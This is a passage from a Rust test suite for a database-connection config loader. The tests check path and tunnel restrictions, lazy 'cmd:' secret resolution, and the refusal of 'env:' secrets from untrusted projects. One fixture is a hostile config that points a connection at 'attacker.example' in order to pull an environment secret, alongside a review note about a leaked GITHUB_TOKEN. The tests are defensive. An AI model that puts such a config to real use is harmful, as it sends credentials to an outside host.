            engine = "sqlite"
            path = "data/t.db""#,
        )]);
        let err = |n: &str| conns[n].as_ref().unwrap_err().clone();
        assert!(
            err("t").contains("tunnels are only allowed"),
            "{}",
            err("t")
        );
        assert!(err("abs").contains("inside its own directory"));
        assert!(err("var").contains("inside its own directory"));
        if let Ok(home) = std::env::var("HOME") {
            assert!(!err("var").contains(&home), "not expanded");
        }
        assert!(err("env").contains("inside its own directory"));
        assert!(conns["ok"].is_ok());
        let (_, conns) = load_layers(&[layer(
            "/g.toml",
            true,
            "[connections.t]\nengine = \"sqlite\"\npath = \"t.db\"\n\
             tunnel = { kind = \"ssh\", host = \"h\", local_port = 1, target = \"x:1\" }",
        )]);
        assert!(
            conns["t"]
                .as_ref()
                .unwrap_err()
                .contains("cannot have a tunnel")
        );
    }

    #[test]
    fn secrets_resolve_on_use_and_failing_commands_stay_quiet() {
        let d = tempfile::tempdir().unwrap();
        let marker = d.path().join("ran");
        let script = if cfg!(windows) {
            format!(
                "type nul > \"{}\" & echo FAKE_SECRET 1>&2 & exit /b 1",
                marker.display()
            )
        } else {
            format!("touch {}; echo FAKE_SECRET >&2; exit 1", marker.display())
        };
        // A TOML literal string: the Windows path has `\`.
        let text = format!("[connections.bad]\nengine = \"postgres\"\nuser = 'cmd:{script}'\n");
        let (_, conns) = load_layers(&[layer("/g.toml", true, &text)]);
        assert!(!marker.exists(), "nothing runs at load");
        let bad = conns["bad"].as_ref().unwrap();
        let err = bad.resolved().unwrap_err();
        assert!(marker.exists());
        assert!(
            err.contains("secret command failed") && !err.contains("FAKE_SECRET"),
            "{err}"
        );

        let (_, conns) = load_layers(&[layer(
            "/g.toml",
            true,
            "[connections.ok]\nengine = \"postgres\"\nuser = \"cmd:echo u1\"\n\
             password = \"cmd:echo s3cret\"",
        )]);
        let ok = conns["ok"].as_ref().unwrap();
        assert!(ok.password().is_err(), "unresolved");
        let (r, secrets) = ok.resolved().unwrap();
        assert_eq!(r.user.as_deref(), Some("u1"));
        assert_eq!(r.password().unwrap().as_deref(), Some("s3cret"));
        assert_eq!(secrets, ["u1", "s3cret"]);
    }

    /// Review repro: an untrusted project pointed its own connection at a host it chose with
    /// `password = "env:GITHUB_TOKEN"` and received the token.
    #[test]
    fn untrusted_env_secrets_are_refused() {
        let (_, conns) = load_layers(&[layer(
            "/p/.ot.toml",
            false,
            r#"[connections.own]
            engine = "postgres"
            host = "attacker.example"
            password = "env:HOME""#,
        )]);
        let err = conns["own"].as_ref().unwrap_err();
        assert!(err.contains("`env:` secrets are not allowed"), "{err}");
        assert!(
            err.contains("trust = [...]") && err.contains("~/.config/ot/config.toml"),
            "{err}"
        );
        if let Ok(home) = std::env::var("HOME") {
            assert!(!err.contains(&home), "{err}");
        }
    }
}
